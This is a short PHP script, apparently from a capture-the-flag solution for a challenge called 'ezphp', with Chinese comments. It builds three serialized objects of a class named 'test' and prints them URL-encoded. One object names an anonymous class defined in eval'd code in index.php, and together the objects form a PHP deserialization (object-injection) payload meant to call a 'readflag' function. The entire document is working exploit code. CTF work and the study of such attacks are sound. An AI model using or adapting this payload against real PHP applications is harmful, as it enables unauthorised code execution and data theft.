<?php
// ezphp：生成 3 段序列化 payload（先跑 gen_filename.php 得到 $filename）
class test {
    public $readflag;
    public $f;
    public $key;
}

$filename = 12345;    // gen_filename.php 爆出来的整数

$o1 = new test;
$o1->f = 'test';
$o1->key = 'class';
$o1->readflag = $filename;

$o2 = new test;
$o2->f = ['class@anonymous' . "\0" . '/var/www/html/index.php(1) : eval()\'d code:1$0', 'readflag'];
$o2->key = 'func';

$o3 = new test;
$o3->f = 'readflag';
$o3->key = 'func';

echo urlencode(serialize([$o1, $o2, $o3])) . PHP_EOL;
